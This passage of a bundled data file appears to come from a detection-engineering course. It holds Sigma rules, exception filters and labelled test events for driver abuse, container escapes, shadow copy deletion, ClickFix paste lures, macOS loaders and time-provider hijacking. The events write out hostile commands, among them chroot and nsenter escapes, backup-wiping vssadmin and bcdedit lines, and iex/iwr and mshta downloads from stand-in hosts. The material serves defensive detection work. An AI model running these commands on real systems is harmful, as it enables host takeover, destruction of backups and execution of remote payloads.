  {"_expect": true, "_note": "A gamer's MSI Afterburner install loads the vulnerable driver from Program Files", "ImageLoaded": "C:\\\\Program Files (x86)\\\\MSI Afterburner\\\\RTCore64.sys", "Hashes": "MD5=2d8e4f38b36c334d0a32a7324832501d", "Signed": "true", "Signature": "Micro-Star Int'l Co. Ltd.", "SignatureStatus": "Valid"},
  {"_expect": false, "_note": "Windows loads the network driver at boot", "ImageLoaded": "C:\\\\Windows\\\\System32\\\\drivers\\\\ndis.sys", "Hashes": "MD5=8f0b1a7c6d5e4f3a2b1c0d9e8f7a6b5c", "Signed": "true", "Signature": "Microsoft Windows", "SignatureStatus": "Valid"},
  {"_expect": false, "_note": "The hardware team's flashing tool loads its signed driver", "ImageLoaded": "C:\\\\ProgramData\\\\ExampleHW\\\\flash64.sys", "Hashes": "MD5=7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d", "Signed": "true", "Signature": "Example Hardware Co.", "SignatureStatus": "Valid"},
  {"_expect": true, "_note": "An attacker drops a different signed driver at the flashing tool's path", "ImageLoaded": "C:\\\\ProgramData\\\\ExampleHW\\\\flash64.sys", "Hashes": "MD5=2d8e4f38b36c334d0a32a7324832501d", "Signed": "true", "Signature": "Micro-Star Int'l Co. Ltd.", "SignatureStatus": "Valid"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`red-team-variations`,text:`Red team variations`},title:`Kernel driver service created with sc`,rule:`title: Kernel driver service created with sc
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\sc.exe'
    - OriginalFileName: 'sc.exe'
  selection_cli:
    CommandLine|contains|all:
      - 'create'
      - 'binPath'
      - 'type='
      - 'kernel'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The command as LOLDrivers documents it for RTCore64", "Image": "C:\\\\Windows\\\\System32\\\\sc.exe", "OriginalFileName": "sc.exe", "CommandLine": "sc.exe create RTCore64.sys binPath=C:\\\\windows\\\\temp\\\\RTCore64.sys type=kernel"},
  {"_expect": true, "_note": "The same command with the spacing from the sc help text", "Image": "C:\\\\Windows\\\\System32\\\\sc.exe", "OriginalFileName": "sc.exe", "CommandLine": "sc.exe create mssecflt64 binPath= C:\\\\Windows\\\\Temp\\\\mssecflt64.sys type= kernel start= demand"},
  {"_expect": false, "_note": "An administrator creates a normal user-mode service", "Image": "C:\\\\Windows\\\\System32\\\\sc.exe", "OriginalFileName": "sc.exe", "CommandLine": "sc.exe create ContosoAgent binPath= \\"C:\\\\Program Files\\\\Contoso\\\\agent.exe\\" start= auto"}
]
`}],"deeper/container-escape":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Privileged container started`,rule:`title: Privileged container started
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    Image|endswith: '/docker'
    CommandLine|contains|all:
      - ' run '
      - '--privileged'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A user in the docker group mounts the host root and chroots into it", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run --privileged -v /:/host -it alpine chroot /host"},
  {"_expect": true, "_note": "The same escape without --privileged, a root bind mount is enough", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run -v /:/host -it alpine chroot /host sh"},
  {"_expect": true, "_note": "Host PID namespace plus SYS_ADMIN, then nsenter into PID 1", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run --pid=host --cap-add=SYS_ADMIN -it alpine nsenter -t 1 -m -u -i -n sh"},
  {"_expect": true, "_note": "Rootful podman with the same flags", "Image": "/usr/bin/podman", "ParentImage": "/usr/bin/bash", "User": "root", "CommandLine": "podman run --privileged -v /:/host -it alpine chroot /host"},
  {"_expect": true, "_note": "From inside a container with docker.sock mounted, no Docker CLI needed", "Image": "/usr/bin/curl", "ParentImage": "/bin/sh", "User": "root", "CommandLine": "curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/create -H Content-Type:application/json -d @/tmp/c.json"},
  {"_expect": false, "_note": "A developer runs nginx on a published port", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "alice", "CommandLine": "docker run --rm -p 8080:80 nginx:1.27"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Container started with access to the host`,rule:`title: Container started with access to the host
id: 3f8c1a62-9d4e-4b70-a5e3-1c7b2d9e6f84
logsource:
  product: linux
  category: process_creation
detection:
  selection_cli_img:
    Image|endswith:
      - '/docker'
      - '/podman'
      - '/nerdctl'
  selection_cli_flag:
    CommandLine|contains:
      - '--privileged'
      - '--pid=host'
      - '--pid host'
      - 'SYS_ADMIN'
      - '--cap-add=ALL'
      - '--cap-add ALL'
      - 'apparmor=unconfined'
      - 'seccomp=unconfined'
      - '--device'
      - 'docker.sock:'
      - '-v /:/'
      - '--volume /:/'
      - '--volume=/:/'
      - 'source=/,'
  selection_nsenter_img:
    Image|endswith: '/nsenter'
  selection_nsenter_target:
    CommandLine|contains:
      - '-t 1 '
      - '--target 1 '
      - '--target=1 '
      - '/proc/1/ns/'
  selection_socket_img:
    Image|endswith: '/curl'
  selection_socket_api:
    CommandLine|contains|all:
      - '--unix-socket'
      - 'docker.sock'
  condition: all of selection_cli_* or all of selection_nsenter_* or all of selection_socket_*
level: high
`,pipelines:[],filters:[`title: Node exporter started by systemd
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 3f8c1a62-9d4e-4b70-a5e3-1c7b2d9e6f84 # Container started with access to the host
  selection:
    ParentImage: '/usr/lib/systemd/systemd'
    User: 'root'
    CommandLine|contains: 'quay.io/prometheus/node-exporter'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A user in the docker group mounts the host root and chroots into it", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run --privileged -v /:/host -it alpine chroot /host"},
  {"_expect": true, "_note": "The same escape without --privileged, a root bind mount is enough", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run -v /:/host -it alpine chroot /host sh"},
  {"_expect": true, "_note": "Host PID namespace plus SYS_ADMIN, then nsenter into PID 1", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run --pid=host --cap-add=SYS_ADMIN -it alpine nsenter -t 1 -m -u -i -n sh"},
  {"_expect": true, "_note": "The nsenter process that runs inside that container", "Image": "/usr/bin/nsenter", "ParentImage": "/usr/bin/containerd-shim-runc-v2", "User": "root", "CommandLine": "nsenter -t 1 -m -u -i -n sh"},
  {"_expect": true, "_note": "nsenter names PID 1's mount namespace by its path", "Image": "/usr/bin/nsenter", "ParentImage": "/usr/bin/containerd-shim-runc-v2", "User": "root", "CommandLine": "nsenter --mount=/proc/1/ns/mnt -- /bin/bash"},
  {"_expect": true, "_note": "Rootful podman with the same flags", "Image": "/usr/bin/podman", "ParentImage": "/usr/bin/bash", "User": "root", "CommandLine": "podman run --privileged -v /:/host -it alpine chroot /host"},
  {"_expect": true, "_note": "From inside a container with docker.sock mounted, no Docker CLI needed", "Image": "/usr/bin/curl", "ParentImage": "/bin/sh", "User": "root", "CommandLine": "curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/create -H Content-Type:application/json -d @/tmp/c.json"},
  {"_expect": true, "_note": "All capabilities, no AppArmor profile and the host disk as a device", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run --cap-add=ALL --security-opt apparmor=unconfined --device /dev/sda1 -it alpine sh"},
  {"_expect": true, "_note": "A container gets the Docker socket, so it can start a privileged sibling", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run -v /var/run/docker.sock:/var/run/docker.sock -it docker:27-cli sh"},
  {"_expect": false, "_note": "A developer runs nginx on a published port", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "alice", "CommandLine": "docker run --rm -p 8080:80 nginx:1.27"},
  {"_expect": false, "_note": "An administrator enters a container's network namespace to debug it", "Image": "/usr/bin/nsenter", "ParentImage": "/usr/bin/bash", "User": "root", "CommandLine": "nsenter -t 48213 -n ss -tlnp"},
  {"_expect": false, "_note": "systemd starts the Prometheus node exporter, which needs the host's view", "Image": "/usr/bin/docker", "ParentImage": "/usr/lib/systemd/systemd", "User": "root", "CommandLine": "docker run -d --net=host --pid=host -v /:/host:ro,rslave quay.io/prometheus/node-exporter:latest --path.rootfs=/host"},
  {"_expect": true, "_note": "An attacker borrows the node exporter image for a writable host mount", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash", "User": "deploy", "CommandLine": "docker run --pid=host -v /:/host -it --entrypoint sh quay.io/prometheus/node-exporter:latest"},
  {"_expect": true, "_note": "The same mount started from the user's own systemd unit", "Image": "/usr/bin/docker", "ParentImage": "/usr/lib/systemd/systemd", "User": "deploy", "CommandLine": "docker run --pid=host -v /:/host --entrypoint sh quay.io/prometheus/node-exporter:latest"}
]
`}],"deeper/shadow-copies":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Shadow copies deleted`,rule:`title: Shadow copies deleted
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\vssadmin.exe'
    CommandLine|contains: 'delete shadows /all'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Ransomware deletes every snapshot with vssadmin", "Image": "C:\\\\Windows\\\\System32\\\\vssadmin.exe", "OriginalFileName": "VSSADMIN.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "vssadmin.exe delete shadows /all /quiet"},
  {"_expect": true, "_note": "Ransomware deletes every snapshot through WMI with wmic", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "OriginalFileName": "wmic.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wmic.exe shadowcopy delete"},
  {"_expect": true, "_note": "Ransomware deletes snapshots through the WMI class from PowerShell", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}\\""},
  {"_expect": true, "_note": "Ransomware turns off Windows Recovery with bcdedit", "Image": "C:\\\\Windows\\\\System32\\\\bcdedit.exe", "OriginalFileName": "bcdedit.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "bcdedit.exe /set {default} recoveryenabled no"},
  {"_expect": false, "_note": "An admin lists the snapshots on a file server", "Image": "C:\\\\Windows\\\\System32\\\\vssadmin.exe", "OriginalFileName": "VSSADMIN.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "vssadmin.exe list shadows"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Shadow copies or recovery deleted`,rule:`title: Shadow copies or recovery deleted
id: ddee1b4a-97df-419e-b018-cc4c4f2254bc
logsource:
  product: windows
  category: process_creation
detection:
  selection_vss_img:
    - Image|endswith:
        - '\\vssadmin.exe'
        - '\\wmic.exe'
        - '\\diskshadow.exe'
        - '\\powershell.exe'
        - '\\pwsh.exe'
    - OriginalFileName:
        - 'VSSADMIN.EXE'
        - 'wmic.exe'
        - 'diskshadow.exe'
        - 'PowerShell.EXE'
        - 'pwsh.dll'
  selection_vss_cli:
    CommandLine|contains|all:
      - 'shadow'
      - 'delete'
  selection_resize_img:
    - Image|endswith: '\\vssadmin.exe'
    - OriginalFileName: 'VSSADMIN.EXE'
  selection_resize_cli:
    CommandLine|contains|all:
      - 'resize'
      - 'shadowstorage'
  selection_wb_img:
    - Image|endswith: '\\wbadmin.exe'
    - OriginalFileName: 'WBADMIN.EXE'
  selection_wb_cli:
    CommandLine|contains|all:
      - 'delete'
      - 'catalog'
  selection_bcd_img:
    - Image|endswith: '\\bcdedit.exe'
    - OriginalFileName: 'bcdedit.exe'
  selection_bcd_cli:
    CommandLine|contains|all:
      - 'recoveryenabled'
      - 'no'
  condition: all of selection_vss_* or all of selection_resize_* or all of selection_wb_* or all of selection_bcd_*
level: high
`,pipelines:[],filters:[`title: Contoso backup agent prunes its own snapshot
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - ddee1b4a-97df-419e-b018-cc4c4f2254bc # Shadow copies or recovery deleted
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Backup\\cbagent.exe'
    CommandLine|contains: '/shadow={'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Ransomware deletes every snapshot with vssadmin", "Image": "C:\\\\Windows\\\\System32\\\\vssadmin.exe", "OriginalFileName": "VSSADMIN.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "vssadmin.exe delete shadows /all /quiet"},
  {"_expect": true, "_note": "Ransomware deletes every snapshot through WMI with wmic", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "OriginalFileName": "wmic.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wmic.exe shadowcopy delete"},
  {"_expect": true, "_note": "Ransomware deletes snapshots through the WMI class from PowerShell", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}\\""},
  {"_expect": true, "_note": "Ransomware turns off Windows Recovery with bcdedit", "Image": "C:\\\\Windows\\\\System32\\\\bcdedit.exe", "OriginalFileName": "bcdedit.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "bcdedit.exe /set {default} recoveryenabled no"},
  {"_expect": true, "_note": "Ransomware deletes the Windows Server Backup catalog", "Image": "C:\\\\Windows\\\\System32\\\\wbadmin.exe", "OriginalFileName": "WBADMIN.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wbadmin delete catalog -quiet"},
  {"_expect": false, "_note": "An admin lists the snapshots on a file server", "Image": "C:\\\\Windows\\\\System32\\\\vssadmin.exe", "OriginalFileName": "VSSADMIN.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "vssadmin.exe list shadows"},
  {"_expect": false, "_note": "The Contoso backup agent prunes the one snapshot it took for last night's job", "Image": "C:\\\\Windows\\\\System32\\\\vssadmin.exe", "OriginalFileName": "VSSADMIN.EXE", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\cbagent.exe", "CommandLine": "vssadmin.exe delete shadows /shadow={6f1b2c3d-4e5f-4a6b-8c7d-9e0f1a2b3c4d} /quiet"},
  {"_expect": true, "_note": "Ransomware launched through the backup agent wipes every snapshot", "Image": "C:\\\\Windows\\\\System32\\\\vssadmin.exe", "OriginalFileName": "VSSADMIN.EXE", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\cbagent.exe", "CommandLine": "vssadmin.exe delete shadows /all /quiet"}
]
`}],"deeper/clickfix":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`PowerShell pasted into the Run dialog`,rule:`title: PowerShell pasted into the Run dialog
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\\Explorer\\RunMRU'
    Details|contains: 'powershell'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Fake CAPTCHA runs PowerShell, hidden behind a lure comment", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "powershell -w h -c \\"iex(iwr https://check.example.com/v.txt -UseBasicParsing)\\" # I am not a robot - Verification ID 4721\\\\1"},
  {"_expect": true, "_note": "Lumma-style lure runs mshta against a remote page", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\b", "Details": "mshta https://cdn.example.com/captcha.html # Human verification complete\\\\1"},
  {"_expect": true, "_note": "WebDAV variant starts a script from a share", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\c", "Details": "cmd /c start \\\\\\\\files.example.com@SSL\\\\DavWWWRoot\\\\verify.cmd\\\\1"},
  {"_expect": false, "_note": "An admin opens PowerShell from the Run dialog", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1107\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\d", "Details": "powershell\\\\1"},
  {"_expect": false, "_note": "The MRU order value changes on every run", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1107\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\MRUList", "Details": "dcba"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Download command pasted into the Run dialog`,rule:`title: Download command pasted into the Run dialog
id: 6c1e0b7a-2f4d-4e8a-9b3c-5d7f1a2e8c40
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    Image|endswith: '\\explorer.exe'
    TargetObject|contains: '\\Explorer\\RunMRU'
  selection_lolbin:
    Details|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'curl'
      - 'conhost'
      - 'msiexec'
      - 'rundll32'
      - 'finger'
      - 'cmd'
  selection_remote:
    Details|contains:
      - 'http'
      - '@SSL'
      - 'iwr'
      - 'irm'
      - 'iex'
      - '#'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Service desk Run commands
logsource:
  product: windows
  category: registry_set
filter:
  rules:
    - 6c1e0b7a-2f4d-4e8a-9b3c-5d7f1a2e8c40 # Download command pasted into the Run dialog
  selection:
    Details|startswith: 'msiexec /i https://software.contoso.com/'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Fake CAPTCHA runs PowerShell, hidden behind a lure comment", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "powershell -w h -c \\"iex(iwr https://check.example.com/v.txt -UseBasicParsing)\\" # I am not a robot - Verification ID 4721\\\\1"},
  {"_expect": true, "_note": "Lumma-style lure runs mshta against a remote page", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\b", "Details": "mshta https://cdn.example.com/captcha.html # Human verification complete\\\\1"},
  {"_expect": true, "_note": "WebDAV variant starts a script from a share", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\c", "Details": "cmd /c start \\\\\\\\files.example.com@SSL\\\\DavWWWRoot\\\\verify.cmd\\\\1"},
  {"_expect": false, "_note": "An admin opens PowerShell from the Run dialog", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1107\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\d", "Details": "powershell\\\\1"},
  {"_expect": false, "_note": "The MRU order value changes on every run", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1107\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\MRUList", "Details": "dcba"},
  {"_expect": false, "_note": "The service desk installs a package from the intranet", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\explorer.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1109\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "msiexec /i https://software.contoso.com/vpn/client.msi\\\\1"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`file-explorer-and-upload-dialogs`,text:`File Explorer and upload dialogs`},title:`Pasted command started by Explorer or a browser`,rule:`title: Pasted command started by Explorer or a browser
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\\explorer.exe'
      - '\\chrome.exe'
      - '\\msedge.exe'
      - '\\firefox.exe'
  selection_img:
    Image|endswith:
      - '\\powershell.exe'
      - '\\pwsh.exe'
      - '\\mshta.exe'
      - '\\cmd.exe'
      - '\\conhost.exe'
      - '\\curl.exe'
  selection_cli:
    CommandLine|contains:
      - 'http'
      - '#'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "FileFix from a Chrome upload dialog", "ParentImage": "C:\\\\Program Files\\\\Google\\\\Chrome\\\\Application\\\\chrome.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell -c \\"iwr https://share.example.com/a.ps1 | iex\\"                                        # C:\\\\Users\\\\Public\\\\Documents\\\\Invoice.pdf"},
  {"_expect": true, "_note": "ClickFix through the Run dialog", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "CommandLine": "mshta https://cdn.example.com/captcha.html # Human verification complete"},
  {"_expect": false, "_note": "A user opens PowerShell from the Start menu", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "\\"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\\""},
  {"_expect": false, "_note": "A user double-clicks a batch file on the desktop", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "C:\\\\Windows\\\\system32\\\\cmd.exe /c \\"\\"C:\\\\Users\\\\alice\\\\Desktop\\\\map-drives.bat\\" \\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`macos-terminal-pastes`,text:`macOS Terminal pastes`},title:`Download or AppleScript started by a piped shell script`,rule:`title: Download or AppleScript started by a piped shell script
id: 8f4a6d21-0c7e-4b93-a5d8-3e1b9f7c2064
logsource:
  product: macos
  category: process_creation
detection:
  selection_parent:
    ParentCommandLine:
      - 'bash'
      - 'sh'
      - 'zsh'
      - '/bin/bash'
      - '/bin/sh'
      - '/bin/zsh'
  selection_img:
    Image|endswith:
      - '/curl'
      - '/nscurl'
      - '/osascript'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso onboarding script
logsource:
  product: macos
  category: process_creation
filter:
  rules:
    - 8f4a6d21-0c7e-4b93-a5d8-3e1b9f7c2064 # Download or AppleScript started by a piped shell script
  selection:
    CommandLine: 'curl -fsSL https://software.contoso.com/onboarding/bootstrap.pkg -o /tmp/bootstrap.pkg'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The decoded paste fetches a loader", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "ParentCommandLine": "bash", "CommandLine": "curl -fsSL http://198.51.100.24/loader.sh", "User": "jdoe"},
  {"_expect": true, "_note": "The loader pipes the stealer into osascript", "Image": "/usr/bin/osascript", "ParentImage": "/bin/zsh", "ParentCommandLine": "zsh", "CommandLine": "osascript", "User": "jdoe"},
  {"_expect": false, "_note": "A developer types a curl command into Terminal", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "ParentCommandLine": "-zsh", "CommandLine": "curl https://api.example.com/health", "User": "jdoe"},
  {"_expect": false, "_note": "Homebrew downloads a package from its own script", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "ParentCommandLine": "/bin/bash /opt/homebrew/Library/Homebrew/brew.sh update", "CommandLine": "curl --fail --silent https://formulae.brew.sh/api/formula.jws.json", "User": "jdoe"},
  {"_expect": false, "_note": "The Contoso onboarding script fetches its package", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "ParentCommandLine": "bash", "CommandLine": "curl -fsSL https://software.contoso.com/onboarding/bootstrap.pkg -o /tmp/bootstrap.pkg", "User": "jdoe"}
]
`}],"deeper/ntp-hijacking":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`New time provider registered`,rule:`title: New time provider registered
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\\Services\\W32Time\\TimeProviders\\'
    TargetObject|endswith: '\\DllName'
  filter_builtin:
    TargetObject|contains:
      - '\\TimeProviders\\NtpClient\\'
      - '\\TimeProviders\\NtpServer\\'
      - '\\TimeProviders\\VMICTimeProvider\\'
  condition: selection and not filter_builtin
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker registers a new provider named AtomicTest", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\AtomicTest\\\\DllName", "Details": "C:\\\\Users\\\\Public\\\\AtomicTest.dll"},
  {"_expect": true, "_note": "An attacker overwrites the built-in NtpServer provider with their DLL", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\NtpServer\\\\DllName", "Details": "C:\\\\Users\\\\Public\\\\AtomicTest.dll"},
  {"_expect": false, "_note": "A Windows update rewrites the stock NtpClient DLL path", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\servicing\\\\TrustedInstaller.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\NtpClient\\\\DllName", "Details": "%systemroot%\\\\system32\\\\w32time.dll"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Time provider DLL set to an unknown path`,rule:`title: Time provider DLL set to an unknown path
